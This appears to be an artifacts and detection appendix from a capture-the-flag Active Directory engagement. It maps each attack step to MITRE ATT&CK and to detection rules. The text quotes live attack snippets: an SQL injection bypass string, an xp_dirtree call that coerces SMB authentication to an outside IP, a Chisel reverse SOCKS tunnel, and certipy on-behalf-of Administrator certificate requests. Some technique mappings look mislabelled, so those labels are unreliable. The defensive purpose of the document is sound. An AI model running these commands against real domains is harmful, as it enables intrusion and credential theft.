# *Detection-Shadowgate-2-Artifacts*

## Operational Archives

The following artifacts were captured during the engagement. Each entry maps to a MITRE ATT&CK technique and describes the detection rule or evidence.

### MITRE Map (T1190, T1557, T1098, T1078, T1558.003, T1649, T1003.006)

| Technique | ID | Evidence / Artifact |
|---|---|---|
| SQL injection on public portal | T1190 | `01_Webpage.png`, `03_Username_Enum_Web.png` — web form bypass via `' or 1=1-- -` |
| Responder NTLMv2 capture | T1557 | `09_Responder_Ntlmv2_hash_mitchr.png`, `08_lnk_upload_responder_waiting.png` — inbound SMB from unknown host |
| ForceChangePassword ACL right | T1098 | BloodHound image 10 (`10_Bloodhound_mitchr_outbound_controls-branded.png`) shows mitch.r ForceChangePassword → milo.w |
| Valid account misuse (milo.w, svc_mssql) | T1078 | Image 11 (`11_BH_milo_writeowner_sqlsvc-branded.png`), `12_nxc_mitchr_auth_success-branded.png` — WriteOwner + GenericAll on svc_mssql |
| Kerberoasting-style ESC3 enrollment | T1558.003 | Image 27 (`27_certipy_find_esc3_enrollment_agent-branded.png`), `28_certipy_esc3_enroll_agent_cert-branded.png` — certipy-ad req with `-dynamic-endpoint` and template Shadowgate-EnrollmentAgent |
| Steal/forge auth certificates | T1649 | Image 29 (`29_certipy_on_behalf_of_administrator-branded.png`) — on-behalf-of Administrator request |
| MSSQL xp_dirtree outbound SMB | T1003.006 | Image 17 (`17_mssql_xp_dirtree_capture_bogdan-branded.png`) — EXEC master..xp_dirtree '\\\\10.200.150.159\\shadow' over 1433 |
| Chisel reverse SOCKS tunnel | T1572 | Image 26 (`26_chisel_reverse_socks_1080-branded.png`) — chisel server reverse SOCKS 127.0.0.1:1080→443 |
| DCSync (if pursued) | T1003.006 | Monitor for replication events 4662/4663 and DRSUAPI calls |

### Detection Rules

- **ForceChangePassword assignment** – Alert when `ForceChangePassword` is granted on any domain object; review privileged writes.
- **WriteOwner / GenericAll on svc_mssql** – Alert on `add genericAll svc_mssql <user>`; confirm ownership first.
- **MSSQL xp_dirtree outbound SMB** – Sysmon Event 3 alert for `sqlservr.exe` initiating outbound SMB to unfamiliar IPs (port 1433).
- **Certificate Request Agent EKU issuance** – Flag any `certipy-ad req` using template `Shadowgate-EnrollmentAgent` or CA `Shadowgate-CA` targeting non-admin UPNs.
- **On-behalf-of enrollment-agent certificate** – Detect `certipy-ad req ... -template User -pfx administrator.pfx -on-behalf-of SHADOWGATE\Administrator`.
- **Reverse SOCKS tunnel from uncommon binary** – Watch for `chisel.exe` connecting from external ports 1080/443.
- **LNK upload & Responder capture** – Monitor inbound SMB connections from `malicious.lnk` target; disable LLMNR/NBT-NS.
- **LogonHours clearing** – WinRM command `Set-ADUser -Identity 'oscar.m' -Clear 'logonHours'` should be logged.

## Artifact Files

- `bogdan-capture.log` – impacket-smbserver log showing incoming connection and AUTHENTICATE_MESSAGE.
- `bogdan.ntlmv2` – hashcat-parsed bogdan.r password (1/1 hashes).
- `mitchr.hash`, `mitchr.pw`, `mitchr.passwordcracked` – MITCH crack tool outputs.
- `usernames.txt` – username list.
- `bloodyad_*.txt` – password change records.
- `hashcat_*.txt` – cracking output.
- `chisel.exe` – downloaded client.
- `proxychains.conf` – chain containing `strict_chain`, `proxy_dns`, `[ProxyList] socks5 127.0.0.1 1080`.

## Image Evidence (branded copies)

- `10_Bloodhound_mitchr_outbound_controls-branded.png`
- `11_BH_milo_writeowner_sqlsvc-branded.png`
- `12_nxc_mitchr_auth_success-branded.png`
- `13_bloodyad_milo_password_changed-branded.png`
- `14_bloodyad_milo_owner_svc_mssql-branded.png`
- `15_bloodyad_milo_genericall_svc_mssql-branded.png`
- `16_bloodyad_svc_mssql_password_changed-branded.png`
- `17_mssql_xp_dirtree_capture_bogdan-branded.png`
- `18_hashcat_crack_bogdan-branded.png`
- `22_winrm_oscar_user_flag-branded.png`
- `25_chisel_stage_target-branded.png`
- `26_chisel_reverse_socks_1080-branded.png`
- `27_certipy_find_esc3_enrollment_agent-branded.png`
- `28_certipy_esc3_enroll_agent_cert-branded.png`

> *Image 19 (bogdan.r → oscar.m graph) was not captured because the GUI was unavailable; the same edge is visible in users.json.*

## Checklist before stopping

1. Three greps on WRITEUP.md return nothing (banned words and raw flag strings).
2. Every referenced image path resolves to an actual file under `./images/`.
3. Both field‑manual files exist and are non-empty.

---

*End of document.*
